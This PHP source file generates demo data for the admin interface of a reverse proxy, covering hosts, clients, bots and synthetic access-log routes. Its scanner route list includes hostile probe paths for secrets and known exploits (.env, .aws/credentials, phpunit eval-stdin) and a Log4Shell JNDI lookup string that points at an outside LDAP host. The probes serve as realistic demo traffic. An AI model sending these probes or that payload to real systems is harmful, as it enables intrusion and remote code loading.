<?php

namespace App\Demo\Apps;

use App\Http\Support\Format;
use DateTimeImmutable;
use DateTimeZone;
use Illuminate\Support\Carbon;
use Illuminate\Support\Facades\Http;
use Random\Randomizer;

/**
 * PK95 Proxy in demo mode: the reverse proxy of Muster GmbH (core-demo-world) with its hosts,
 * access log, statistics, page views, web firewall, bans, certificates and streams.
 *
 * Traffic comes from one request generator (office PCs, sync clients, employees at home,
 * Uptime monitors, bots, scanners, visitors of share links). The access log draws it minute by
 * minute (stable per minute, so live mode shows new rows), the statistics take their shares
 * from a fixed sample of it and their volume from the same per-minute counts.
 */
class ProxyDemo extends DemoApp
{
    /** newest PK95 Proxy the module fully supports (web firewall with central settings: 1.9.0+) */
    public const VERSION = '1.10.2';

    /** public IPv4 of the office: requests "directly on the IP" use it as host */
    private const PUBLIC_IP = '198.51.100.24';

    /** Paperless-ngx had an outage of 4 minutes, about 6 hours ago (seconds before now) */
    private const OUTAGE_START = 6 * 3600 + 4 * 60;

    private const OUTAGE_END = 6 * 3600;

    /** ids of the access log: minutes since this one, 256 per minute */
    private const ID_BASE_MINUTE = 29_000_000;

    /** requests per second by local hour on a working day */
    private const RATE = [0.16, 0.14, 0.13, 0.13, 0.14, 0.18, 0.35, 0.85, 1.55, 1.7, 1.65, 1.55, 1.15, 1.45, 1.6, 1.5, 1.25, 0.85, 0.55, 0.45, 0.4, 0.32, 0.24, 0.19];

    // ---- hosts ------------------------------------------------------------------------

    /**
     * id → [domains, kind, scheme, upstream host, port, waf mode, waf inherit, extra fields].
     * Ids 1–6 are fixed (Core's automation links point at them).
     */
    private const HOSTS = [
        1 => [['nextcloud.muster.example'], 'proxy', 'https', '192.168.10.51', 443, 'block', true,
            ['skip_verify' => true, 'notes' => 'Automatisch: Nextcloud (nextcloud)', 'security_headers' => 'strict']],
        2 => [['vault.muster.example'], 'proxy', 'http', '192.168.10.52', 80, 'block', true,
            ['notes' => 'Automatisch: Vaultwarden (vaultwarden)', 'security_headers' => 'strict', 'tls_min' => '1.3']],
        3 => [['git.muster.example'], 'proxy', 'http', '192.168.10.53', 3000, 'detect', false,
            ['notes' => 'Automatisch: Gitea (gitea)']],
        4 => [['wiki.muster.example'], 'proxy', 'http', '192.168.10.54', 80, 'block', true,
            ['notes' => 'Automatisch: BookStack (bookstack)']],
        5 => [['paperless.muster.example'], 'proxy', 'http', '192.168.10.55', 8000, 'detect', true,
            ['notes' => 'Automatisch: Paperless-ngx (paperless)', 'access_list_id' => 3]],
        6 => [['status.muster.example'], 'proxy', 'http', '192.168.10.5', 3002, 'block', true,
            ['notes' => 'Statusseiten von PK95 Uptime']],
        7 => [['home.muster.example'], 'proxy', 'http', '192.168.10.60', 8123, 'detect', true,
            ['notes' => 'Home Assistant (Haustechnik)', 'upstream_host_header' => true]],
        8 => [['cloud.muster.example'], 'redirect', 'http', '', 0, 'off', true,
            ['redirect_url' => 'https://nextcloud.muster.example', 'redirect_code' => 301, 'notes' => 'Alte Adresse aus dem Briefkopf']],
        9 => [['nas.muster.example'], 'proxy', 'https', '192.168.10.20', 5001, 'off', true,
            ['skip_verify' => true, 'access_list_id' => 1, 'notes' => 'Synology DSM, nur im Büro und per VPN']],
        10 => [['shop.muster.example'], 'dead', 'http', '', 0, 'off', true,
            ['notes' => 'Domain reserviert, noch kein Shop']],
        11 => [['crm.muster.example'], 'proxy', 'http', '192.168.10.56', 80, 'detect', true,
            ['enabled' => false, 'access_list_id' => 2, 'notes' => 'Testinstallation, noch nicht freigegeben']],
    ];

    /** days ago each host was created */
    private const CREATED = [1 => 58, 2 => 57, 3 => 41, 4 => 40, 5 => 1, 6 => 55, 7 => 33, 8 => 58, 9 => 50, 10 => 21, 11 => 6];

    /** visitors per day (working day, weekend) by Host header */
    private const VISITORS = [
        'nextcloud.muster.example' => [26, 8], 'vault.muster.example' => [19, 7], 'git.muster.example' => [9, 2],
        'wiki.muster.example' => [22, 3], 'paperless.muster.example' => [8, 1], 'status.muster.example' => [34, 21],
        'home.muster.example' => [5, 4], 'cloud.muster.example' => [4, 2], 'nas.muster.example' => [3, 1],
        'shop.muster.example' => [7, 6], '' => [14, 13], self::PUBLIC_IP => [11, 10], 'autodiscover.muster.example' => [5, 4],
        'mail.muster.example' => [6, 6],
    ];

    // ---- who sends requests ---------------------------------------------------------------

    private const UA_CHROME = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36';

    private const UA_EDGE = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36 Edg/143.0.0.0';

    private const UA_FIREFOX = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:146.0) Gecko/20100101 Firefox/146.0';

    private const UA_SAFARI = 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/26.1 Safari/605.1.15';

    private const UA_IPHONE = 'Mozilla/5.0 (iPhone; CPU iPhone OS 26_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/26.1 Mobile/15E148 Safari/604.1';

    private const UA_ANDROID = 'Mozilla/5.0 (Linux; Android 16; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.7499.52 Mobile Safari/537.36';

    /** office computers (same addresses as in PK95 DNS): ip → [user, user agent] */
    private const LAN_PCS = [
        '192.168.10.101' => ['a.schmidt', self::UA_CHROME], '192.168.10.102' => ['j.weber', self::UA_FIREFOX],
        '192.168.10.103' => ['s.wagner', self::UA_CHROME], '192.168.10.104' => ['m.hoffmann', self::UA_FIREFOX],
        '192.168.10.105' => ['d.koch', self::UA_FIREFOX], '192.168.10.110' => ['l.richter', self::UA_EDGE],
        '192.168.10.111' => ['l.fischer', self::UA_EDGE], '192.168.10.112' => ['j.schaefer', self::UA_CHROME],
        '192.168.10.113' => ['f.neumann', self::UA_CHROME], '192.168.10.114' => ['t.becker', self::UA_SAFARI],
        '192.168.10.150' => ['a.schmidt', self::UA_IPHONE], '192.168.10.151' => ['j.weber', self::UA_IPHONE],
        '192.168.10.153' => ['s.wagner', self::UA_IPHONE], '192.168.10.152' => ['t.becker', self::UA_ANDROID],
    ];

    /** employees outside the office: ip → [country, user, user agent] */
    private const REMOTE = [
        '198.51.100.41' => ['DE', 'a.schmidt', self::UA_CHROME], '198.51.100.57' => ['DE', 's.wagner', self::UA_IPHONE],
        '198.51.100.63' => ['DE', 'j.weber', self::UA_ANDROID], '198.51.100.78' => ['DE', 't.becker', self::UA_SAFARI],
        '198.51.100.85' => ['DE', 'm.hoffmann', self::UA_FIREFOX], '198.51.100.92' => ['DE', 'd.koch', self::UA_FIREFOX],
        '2001:db8:7a3c:4e00::1f' => ['DE', 'm.hoffmann', self::UA_IPHONE], '198.51.100.117' => ['DE', 'l.fischer', self::UA_EDGE],
        '192.0.2.140' => ['AT', 's.wagner', self::UA_IPHONE], '192.0.2.151' => ['CH', 'a.schmidt', self::UA_IPHONE],
        '192.0.2.163' => ['NL', 't.becker', self::UA_SAFARI],
    ];

    /** countries of the visitors of share links and the status page (192.0.2.20 and on) */
    private const EXTERNAL_COUNTRIES = ['DE', 'DE', 'DE', 'DE', 'DE', 'DE', 'AT', 'CH', 'DE', 'FR', 'NL', 'DE', 'GB', 'DE', 'PL', 'IT', 'DE', 'ES', 'DK', 'US', 'DE', 'SE', 'BE', 'DE', 'CZ'];

    /** search engines and AI crawlers: ip → [country, user agent] */
    private const BOTS = [
        '192.0.2.201' => ['US', 'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)'],
        '192.0.2.205' => ['US', 'Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)'],
        '192.0.2.210' => ['US', 'Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko; compatible; GPTBot/1.2; +https://openai.com/gptbot)'],
        '192.0.2.215' => ['SG', 'Mozilla/5.0 (compatible; AhrefsBot/7.0; +http://ahrefs.com/robot/)'],
        '192.0.2.220' => ['US', 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15 (Applebot/0.1; +http://www.apple.com/go/applebot)'],
    ];

    /** scanners and attackers (China and Russia are blocked by the country rule): ip → [country, user agent] */
    private const SCANNERS = [
        '203.0.113.9' => ['VN', 'Mozilla/5.0 (Windows NT 6.1; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/58.0.3029.110 Safari/537.36'],
        '203.0.113.17' => ['US', 'Mozilla/5.0 zgrab/0.x'],
        '203.0.113.28' => ['NL', 'Mozilla/5.0 (compatible; CensysInspect/1.1; +https://about.censys.io/)'],
        '203.0.113.41' => ['BR', 'python-requests/2.32.5'],
        '203.0.113.53' => ['IN', 'curl/8.17.0'],
        '203.0.113.66' => ['US', 'Nuclei - Open-source project (github.com/projectdiscovery/nuclei)'],
        '203.0.113.77' => ['NL', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'],
        '203.0.113.88' => ['FR', 'Go-http-client/1.1'],
        '203.0.113.102' => ['GB', 'Mozilla/5.0 (X11; Linux x86_64; rv:115.0) Gecko/20100101 Firefox/115.0'],
        '203.0.113.119' => ['UA', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36'],
        '203.0.113.150' => ['SG', 'masscan/1.3 (https://github.com/robertdavidgraham/masscan)'],
        '203.0.113.212' => ['BR', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Safari/537.36'],
        '192.0.2.188' => ['US', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36'],
        '192.0.2.41' => ['IN', 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36'],
    ];

    private const UA_SYNC = [
        'Mozilla/5.0 (Windows) mirall/4.0.3 (Nextcloud, windows-10.0.26100 ClientArchitecture: x86_64 OsArchitecture: x86_64)',
        'Mozilla/5.0 (Android) Nextcloud-android/32.0.1',
        'Mozilla/5.0 (iOS) Nextcloud-iOS/7.1.2',
        'Mozilla/5.0 (Macintosh) mirall/4.0.3 (Nextcloud, macos-26.1 ClientArchitecture: arm64 OsArchitecture: arm64)',
    ];

    private const SHARE_TOKENS = ['kR7mXq2Lp9sAbC4', 'Tz3fWn8YbQe6Hj1', 'pL5dVc9MsKa2Rx7', 'Ge4hNt7ZuWq3Fy8'];

    // ---- what they request: [weight, method, path, status, bytes, page, ms, bytes in] ------------

    private const ROUTES = [
        'nextcloud.muster.example' => [
            [10, 'GET', '/apps/files/', 200, 46000, true, 140], [4, 'GET', '/apps/dashboard/', 200, 39000, true, 160],
            [3, 'GET', '/apps/calendar/', 200, 33000, true, 120], [2, 'GET', '/apps/spreed/', 200, 31000, true, 130],
            [2, 'GET', '/apps/files/?dir=/Vertrieb/Angebote%202026', 200, 47000, true, 150], [2, 'GET', '/apps/files/?dir=/Buchhaltung/Rechnungen', 200, 47000, true, 150],
            [1, 'GET', '/login', 200, 14500, true, 60], [1, 'POST', '/login', 303, 0, false, 380, 900],
            [14, 'GET', '/ocs/v2.php/apps/notifications/api/v2/notifications?format=json', 200, 900, false, 35],
            [8, 'PUT', '/ocs/v2.php/apps/user_status/api/v1/heartbeat?format=json', 200, 420, false, 30, 60],
            [10, 'GET', '/dist/core-common.js?v=8f2b4c1e', 304, 0, false, 3], [6, 'GET', '/apps/theming/image/logo?v=12', 304, 0, false, 4],
            [6, 'PROPFIND', '/remote.php/dav/files/{user}/', 207, 8500, false, 60],
            [3, 'GET', '/remote.php/dav/files/{user}/Allgemein/Preisliste%202026.xlsx', 200, 420000, false, 90],
            [2, 'PUT', '/remote.php/dav/files/{user}/Scans/Scan_{n}.pdf', 201, 0, false, 240, 850000],
            [2, 'GET', '/apps/richdocuments/index?fileId={n}', 200, 52000, true, 210], [3, 'GET', '/core/preview?fileId={n}&x=250&y=250', 200, 18000, false, 70],
        ],
        'nextcloud-sync' => [
            [10, 'PROPFIND', '/remote.php/dav/files/{user}/', 207, 6200, false, 55],
            [8, 'GET', '/ocs/v2.php/apps/notifications/api/v2/notifications?format=json', 200, 900, false, 30],
            [5, 'GET', '/status.php', 200, 180, false, 8], [4, 'GET', '/ocs/v1.php/cloud/capabilities?format=json', 200, 6400, false, 25],
            [3, 'GET', '/remote.php/dav/files/{user}/Vertrieb/Kundenliste.xlsx', 200, 240000, false, 80],
            [2, 'PUT', '/remote.php/dav/files/{user}/Dokumente/Notizen.md', 201, 0, false, 90, 4200],
            [2, 'PROPFIND', '/remote.php/dav/files/{user}/Technik/', 207, 14000, false, 70],
            [1, 'MOVE', '/remote.php/dav/uploads/{user}/{n}/.file', 201, 0, false, 180],
        ],
        'nextcloud-share' => [
            [6, 'GET', '/index.php/s/{token}', 200, 28000, true, 120], [3, 'GET', '/index.php/s/{token}/download', 200, 6800000, false, 900],
            [4, 'GET', '/dist/core-common.js?v=8f2b4c1e', 200, 410000, false, 6], [2, 'GET', '/index.php/s/{token}/preview', 200, 64000, false, 80],
        ],
        'vault.muster.example' => [
            [5, 'GET', '/', 200, 9100, true, 18], [10, 'GET', '/api/sync?excludeDomains=true', 200, 64000, false, 45],
            [6, 'GET', '/api/accounts/revision-date', 200, 13, false, 6], [3, 'POST', '/identity/connect/token', 200, 2400, false, 320, 700],
            [4, 'GET', '/icons/{icon}/icon.png', 200, 3200, false, 25], [3, 'GET', '/app/main.{hash}.js', 304, 0, false, 3],
        ],
        'vault-app' => [
            [10, 'GET', '/api/sync?excludeDomains=true', 200, 64000, false, 45], [6, 'GET', '/api/accounts/revision-date', 200, 13, false, 6],
            [2, 'POST', '/identity/connect/token', 200, 2400, false, 310, 700], [3, 'GET', '/api/config', 200, 1800, false, 9],
        ],
        'git.muster.example' => [
            [6, 'GET', '/muster/website', 200, 38000, true, 90], [5, 'GET', '/muster/infrastruktur/src/branch/main/ansible', 200, 34000, true, 110],
            [3, 'GET', '/muster/infrastruktur/pulls', 200, 29000, true, 95], [3, 'GET', '/muster/website/commits/branch/main', 200, 41000, true, 120],
            [2, 'GET', '/user/login', 200, 12000, true, 40], [2, 'GET', '/explore/repos', 200, 26000, true, 80],
            [8, 'GET', '/assets/css/index.css?v=1.25.2', 304, 0, false, 4], [6, 'GET', '/assets/js/index.js?v=1.25.2', 304, 0, false, 4],
            [3, 'GET', '/api/v1/repos/muster/website/issues?state=open', 200, 9400, false, 35],
            [2, 'POST', '/muster/infrastruktur/issues/14/comments', 303, 0, false, 140, 1600],
        ],
        'git-client' => [
            [8, 'GET', '/muster/infrastruktur.git/info/refs?service=git-upload-pack', 200, 3800, false, 60],
            [5, 'POST', '/muster/infrastruktur.git/git-upload-pack', 200, 184000, false, 240, 900],
            [3, 'GET', '/muster/website.git/info/refs?service=git-upload-pack', 200, 2900, false, 55],
            [2, 'POST', '/muster/website.git/git-receive-pack', 200, 1200, false, 420, 64000],
        ],
        'wiki.muster.example' => [
            [6, 'GET', '/books/it-handbuch', 200, 24000, true, 90], [5, 'GET', '/books/it-handbuch/page/vpn-einrichten', 200, 31000, true, 110],
            [4, 'GET', '/books/personal/page/urlaubsantrag', 200, 27000, true, 95], [3, 'GET', '/books/vertrieb/page/preisliste-und-rabatte', 200, 29000, true, 100],
            [3, 'GET', '/search?term=drucker', 200, 22000, true, 180], [2, 'GET', '/books/it-handbuch/page/drucker-einrichten', 200, 26000, true, 100],
            [2, 'GET', '/', 200, 21000, true, 85], [1, 'GET', '/login', 200, 9000, true, 30],
            [8, 'GET', '/dist/app.js?version=v25.11', 304, 0, false, 3], [6, 'GET', '/dist/styles.css?version=v25.11', 304, 0, false, 3],
            [3, 'GET', '/uploads/images/gallery/2026-10/vpn-client.png', 200, 148000, false, 12],
            [2, 'PUT', '/ajax/page/{n}/save-draft', 200, 240, false, 60, 9000],
        ],
        'paperless.muster.example' => [
            [5, 'GET', '/dashboard', 200, 7400, true, 40], [4, 'GET', '/documents?sort=created&reverse=1', 200, 7400, true, 40],
            [3, 'GET', '/documents/{n}/details', 200, 7400, true, 45],
            [10, 'GET', '/api/documents/?page=1&page_size=50&ordering=-created&truncate_content=true', 200, 42000, false, 160],
            [6, 'GET', '/api/documents/{n}/thumb/', 200, 24000, false, 35], [4, 'GET', '/api/ui_settings/', 200, 3100, false, 20],
            [4, 'GET', '/api/tasks/?acknowledged=false', 200, 140, false, 15], [3, 'GET', '/api/statistics/', 200, 900, false, 90],
            [2, 'GET', '/api/documents/{n}/preview/', 200, 380000, false, 120], [1, 'POST', '/api/documents/post_document/', 200, 40, false, 260, 1200000],
            [5, 'GET', '/static/frontend/de-DE/main.js', 304, 0, false, 3],
        ],
        'status.muster.example' => [
            [6, 'GET', '/status/muster', 200, 9800, true, 20], [10, 'GET', '/api/public/status/muster', 200, 4300, false, 15],
            [3, 'GET', '/assets/status-6d1f0a2c.js', 304, 0, false, 3], [1, 'GET', '/', 302, 0, false, 3],
        ],
        'home.muster.example' => [
            [6, 'GET', '/lovelace/0', 200, 6100, true, 30], [3, 'GET', '/energy', 200, 6100, true, 30],
            [5, 'GET', '/frontend_latest/app.{hash}.js', 304, 0, false, 4], [3, 'GET', '/auth/providers', 200, 180, false, 12],
            [4, 'GET', '/api/camera_proxy/camera.eingang?token={hash}', 200, 54000, false, 260],
        ],
        'nas.muster.example' => [
            [4, 'GET', '/', 200, 5200, true, 25], [8, 'POST', '/webapi/entry.cgi', 200, 2600, false, 45, 400],
            [3, 'GET', '/webman/3rdparty/SynologyDrive/index.cgi', 200, 8800, true, 60],
        ],
        'cloud.muster.example' => [
            [6, 'GET', '/', 301, 0, false, 1], [4, 'GET', '/index.php/s/{token}', 301, 0, false, 1],
        ],
        'uptime' => [
            'nextcloud.muster.example' => ['/status.php', 180], 'vault.muster.example' => ['/alive', 32],
            'git.muster.example' => ['/api/healthz', 120], 'wiki.muster.example' => ['/status', 90],
            'paperless.muster.example' => ['/favicon.ico', 15000], 'status.muster.example' => ['/api/public/status/muster', 4300],
            'home.muster.example' => ['/manifest.json', 1400],
        ],
        'bots' => [
            [8, 'GET', '/robots.txt', 200, 120, false, 3], [6, 'GET', '/', 302, 0, false, 4], [3, 'GET', '/login', 200, 14000, true, 50],
            [2, 'GET', '/sitemap.xml', 404, 1900, false, 3], [2, 'GET', '/favicon.ico', 200, 4300, false, 3],
        ],
        'scan' => [
            [8, 'GET', '/.env', 404, 1900, false, 4], [6, 'GET', '/wp-login.php', 404, 1900, false, 5], [4, 'GET', '/.git/config', 404, 1900, false, 4],
            [3, 'GET', '/phpmyadmin/index.php', 404, 1900, false, 5], [3, 'POST', '/xmlrpc.php', 404, 1900, false, 5, 260],
            [3, 'GET', '/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php', 404, 1900, false, 4], [2, 'GET', '/actuator/health', 404, 1900, false, 4],
            [2, 'GET', '/cgi-bin/luci/;stok=/locale', 404, 1900, false, 4], [2, 'GET', '/owa/auth/logon.aspx', 404, 1900, false, 5],
            [2, 'GET', '/autodiscover/autodiscover.json?@zdi/Powershell', 404, 1900, false, 4], [6, 'GET', '/', 404, 1900, false, 3],
            [3, 'GET', '/robots.txt', 404, 1900, false, 3], [2, 'GET', '/server-status', 404, 1900, false, 3],
            [2, 'GET', '/.aws/credentials', 404, 1900, false, 3], [1, 'GET', '/?x=${jndi:ldap://203.0.113.66:1389/a}', 403, 1900, false, 6],
        ],
    ];

    private const ICONS = ['github.com', 'microsoft.com', 'telekom.de', 'ionos.de', 'paypal.com', 'amazon.de'];

    /** @var list<array<string, mixed>>|null the sample the statistics take their shares from */
    private static ?array $sample = null;

    /** @var array<int, int> hour → offset of the display timezone in seconds */
    private array $offsets = [];

    /** @var array<string, array{0: float, 1: float}> local date → dayTotal() */
    private array $dayTotals = [];

    public function manifest(): array
    {
        return [
            'id' => 'proxy',
            'name' => 'PK95 Proxy',
            'version' => self::VERSION,
            'protocol' => 1,
            'icon' => 'globe',
            'menu' => [
                ['key' => 'overview', 'label' => 'Übersicht', 'icon' => 'home'],
                ['key' => 'log', 'label' => 'Zugriffe', 'icon' => 'list'],
                ['key' => 'hosts', 'label' => 'Hosts', 'icon' => 'globe'],
                ['key' => 'views', 'label' => 'Aufrufe', 'icon' => 'eye'],
                ['key' => 'health', 'label' => 'Erreichbarkeit', 'icon' => 'signal'],
                ['key' => 'streams', 'label' => 'Streams', 'icon' => 'arrow-right'],
                ['key' => 'access-lists', 'label' => 'Zugriffslisten', 'icon' => 'lock'],
                ['key' => 'certificates', 'label' => 'Zertifikate', 'icon' => 'key'],
                ['key' => 'security', 'label' => 'Sicherheit', 'icon' => 'shield'],
                ['key' => 'waf', 'label' => 'Web-Firewall', 'icon' => 'fire'],
                ['key' => 'error-pages', 'label' => 'Fehlerseiten', 'icon' => 'warn'],
                ['key' => 'updates', 'label' => 'Wartung', 'icon' => 'refresh'],
                ['key' => 'settings', 'label' => 'Einstellungen', 'icon' => 'cog'],
            ],
            'capabilities' => ['events', 'backup'],
            'events' => ['host.down', 'host.up', 'certificate.issued', 'vulnerability.found', 'update.done', 'update.failed',
                'proxy.waf.spike', 'proxy.waf.mode_changed', 'proxy.waf.rules_failed', 'proxy.waf.rules_updated', 'proxy.waf.central_changed'],
        ];
    }

    protected function get(string $path, array $query): mixed
    {
        $m = [];

        return match (true) {
            $path === '/api/stats' => $this->stats($query),
            $path === '/api/requests' => $this->requests($query),
            $path === '/api/requests/clients' => $this->clients($query),
            $path === '/api/hosts' => array_values(array_map(fn ($id) => $this->host($id), array_keys(self::HOSTS))),
            $path === '/api/hosts/checks' => $this->checks(),
            $path === '/api/hosts/daily' => $this->daily($query),
            $path === '/api/hosts/visitors' => $this->visitors($query),
            $path === '/api/health' => $this->health(),
            $path === '/api/streams' => $this->streams(),
            $path === '/api/access-lists' => $this->accessLists(),
            $path === '/api/certificates' => $this->certificates(),
            $path === '/api/acme-certs' => $this->acmeCerts(),
            (bool) preg_match('#^/api/acme-certs/(\d+)/(fullchain|privkey)\.pem$#', $path, $m) => $this->pem((int) $m[1], $m[2]),
            $path === '/api/error-pages' => $this->errorPages(),
            (bool) preg_match('#^/api/error-pages/preview/([a-z_]+)$#', $path, $m) => $this->errorPreview($m[1]),
            $path === '/api/settings' => $this->settings(),
            $path === '/api/status' => $this->status(),
            $path === '/api/updates' => $this->updates(),
            $path === '/api/security' => $this->security(),
            $path === '/api/blocklists' => $this->blocklists(),
            $path === '/api/waf/status' => $this->wafStatus(),
            $path === '/api/waf/stats' => $this->wafStats($query),
            $path === '/api/waf/events' => $this->wafEvents($query),
            $path === '/api/waf/profiles' => $this->wafProfiles(),
            $path === '/api/waf/groups' => $this->wafGroups(),
            $path === '/api/waf/settings' => $this->wafSettings(),
            (bool) preg_match('#^/api/hosts/(\d+)/waf$#', $path, $m) => isset(self::HOSTS[(int) $m[1]]) ? $this->hostWaf((int) $m[1]) : null,
            default => null,
        };
    }

    protected function write(string $method, string $path, array $body): mixed
    {
        $m = [];
        $now = self::nowMs();

        return match (true) {
            $method === 'DELETE' => self::noContent(),
            $method === 'POST' && $path === '/api/hosts' => self::created(['id' => 12, 'created_at' => $now, 'updated_at' => $now] + $body),
            $method === 'PUT' && (bool) preg_match('#^/api/hosts/(\d+)$#', $path, $m) => ['id' => (int) $m[1], 'created_at' => $now, 'updated_at' => $now] + $body,
            $method === 'PUT' && (bool) preg_match('#^/api/hosts/(\d+)/waf$#', $path, $m) => array_replace(isset(self::HOSTS[(int) $m[1]]) ? $this->hostWaf((int) $m[1]) : [], $body),
            $method === 'POST' && (bool) preg_match('#^/api/hosts/(\d+)/waf/exceptions$#', $path, $m) => self::created(['id' => 90, 'rule_id' => (int) ($body['rule_id'] ?? 0),
                'path_prefix' => (string) ($body['path_prefix'] ?? ''), 'note' => (string) ($body['note'] ?? ''), 'target' => (string) ($body['target'] ?? ''), 'created_at' => $now]),
            $method === 'POST' && $path === '/api/waf/settings/exceptions' => self::created(['id' => 9, 'rule_id' => (int) ($body['rule_id'] ?? 0),
                'path_prefix' => (string) ($body['path_prefix'] ?? ''), 'note' => (string) ($body['note'] ?? ''), 'target' => (string) ($body['target'] ?? ''), 'created_at' => $now]),
            $method === 'PUT' && $path === '/api/waf/settings' => array_replace($this->wafSettings(), $body,
                ['central' => array_replace($this->wafSettings()['central'], (array) ($body['central'] ?? []))]),
            $method === 'PUT' && in_array($path, ['/api/security/guard', '/api/error-pages', '/api/settings'], true) => $body,
            $method === 'POST' && $path === '/api/security/guard/scan' => ['added' => 1, 'matches' => [
                ['ip' => '203.0.113.119', 'country' => 'UA', 'reason' => 'scan', 'detail' => '/.git/config', 'host' => 'wiki.muster.example']]],
            $method === 'POST' && $path === '/api/security/bans' => ['ip' => (string) ($body['ip'] ?? ''), 'ok' => true],
            $method === 'POST' && $path === '/api/blocklists' => self::created(['id' => 'custom-3f9a1c0d2b7e4a51', 'name' => (string) ($body['name'] ?? ''), 'url' => (string) ($body['url'] ?? '')]),
            $method === 'POST' && $path === '/api/acme-certs' => self::created(['id' => 3, 'domain' => (string) ($body['domain'] ?? ''), 'note' => (string) ($body['note'] ?? ''), 'created_at' => $now]),
            $method === 'POST' && $path === '/api/certificates' => self::created(['id' => 'c2', 'name' => (string) (($body['name'] ?? '') ?: 'Eigenes Zertifikat')]),
            $method === 'POST' && in_array($path, ['/api/streams', '/api/access-lists'], true) => self::created(['id' => 9] + $body),
            $method === 'POST' && $path === '/api/updates/request' => Http::response(['ok' => true], 202),
            default => ['ok' => true],
        };
    }

    // ---- hosts --------------------------------------------------------------------------

    /** @return array<string, mixed> a host as GET /api/hosts sends it (with the read-only waf fields) */
    private function host(int $id): array
    {
        [$domains, $kind, $scheme, $upstream, $port, $waf, $inherit, $extra] = self::HOSTS[$id];
        $created = self::nowMs() - self::CREATED[$id] * 86_400_000 - $id * 3_600_000;

        return array_replace([
            'id' => $id, 'access_list_id' => 0, 'tls_min' => '1.2', 'tls_bsi' => false, 'allow_http' => false, 'block_exploits' => true,
            'maintenance' => false, 'maintenance_bypass' => false, 'maintenance_text' => '', 'kind' => $kind, 'redirect_url' => '',
            'redirect_code' => 302, 'redirect_keep_path' => true, 'status_title' => '', 'status_hosts' => [], 'domains' => $domains,
            'scheme' => $scheme, 'upstream_host' => $upstream, 'upstream_port' => $port, 'skip_verify' => false, 'upstream_host_header' => false,
            'hsts' => $kind === 'proxy', 'security_headers' => 'basic', 'enabled' => true, 'notes' => '', 'created_at' => $created,
            'updated_at' => $created + ($id % 3) * 86_400_000,
        ], $extra, ['waf_mode' => $kind === 'proxy' ? $waf : 'off', 'waf_inherit' => $inherit]);
    }

    /** @return array<string, int> domain → host id */
    private static function domainIds(): array
    {
        $out = [];
        foreach (self::HOSTS as $id => $h) {
            foreach ($h[0] as $d) {
                $out[$d] = $id;
            }
        }

        return $out;
    }

    /** Domains of hosts that are switched on. */
    private static function activeDomains(): array
    {
        return array_keys(array_filter(self::domainIds(), fn ($id) => (self::HOSTS[$id][7]['enabled'] ?? true)));
    }

    private function checks(): array
    {
        $out = [];
        foreach (self::HOSTS as $id => $h) {
            $out[] = [
                'host_id' => $id,
                'upstream_known' => $h[1] === 'proxy' && ($h[7]['enabled'] ?? true),
                'upstream_up' => true,
                'domains' => array_map(fn ($d) => ['domain' => $d, 'status' => 'ok', 'issuer' => "Let's Encrypt", 'not_after' => $this->certExpiry($id)], $h[0]),
            ];
        }

        return $out;
    }

    /** Unix seconds: Caddy renews 30 days before; spread so the certificates do not all look alike. */
    private function certExpiry(int $id): int
    {
        $days = [1 => 89, 2 => 64, 3 => 47, 4 => 8, 5 => 89, 6 => 71, 7 => 53, 8 => 76, 9 => 38, 10 => 69, 11 => 84][$id] ?? 60;

        return self::agoTs(-$days * 86400 - 3600 * ($id + 2));
    }

    private function accessLists(): array
    {
        return [
            ['id' => 1, 'name' => 'Intern', 'title' => '', 'mode' => 'any', 'allow' => ['192.168.10.0/24', '10.8.0.0/24'], 'deny' => [],
                'session_hours' => 12, 'users' => [], 'is_internal' => true, 'used_by' => ['nas.muster.example']],
            ['id' => 2, 'name' => 'IT-Admins', 'title' => 'Muster GmbH – IT-Zugang', 'mode' => 'any', 'allow' => ['192.168.10.0/24'], 'deny' => [],
                'session_hours' => 12, 'users' => [['username' => 't.becker'], ['username' => 'd.koch']], 'is_internal' => false, 'used_by' => ['crm.muster.example']],
            ['id' => 3, 'name' => 'Buchhaltung', 'title' => 'Paperless – Anmeldung Buchhaltung', 'mode' => 'any', 'allow' => ['192.168.10.0/24', '10.8.0.0/24'],
                'deny' => ['203.0.113.77'], 'session_hours' => 168, 'users' => [['username' => 'a.schmidt'], ['username' => 'l.fischer'], ['username' => 'j.schaefer']],
                'is_internal' => false, 'used_by' => ['paperless.muster.example']],
        ];
    }

    private function streams(): array
    {
        $now = self::nowMs();
        $streams = [
            ['id' => 1, 'name' => 'Gitea SSH', 'protocol' => 'tcp', 'listen_port' => 2222, 'target_host' => '192.168.10.53', 'target_port' => 22,
                'access_mode' => 'public', 'ip_allow' => [], 'enabled' => true, 'notes' => 'git clone und push über SSH',
                'status' => ['active' => 1, 'total' => 412, 'denied' => 0, 'bytes_in' => 38_400_000, 'bytes_out' => 912_000_000]],
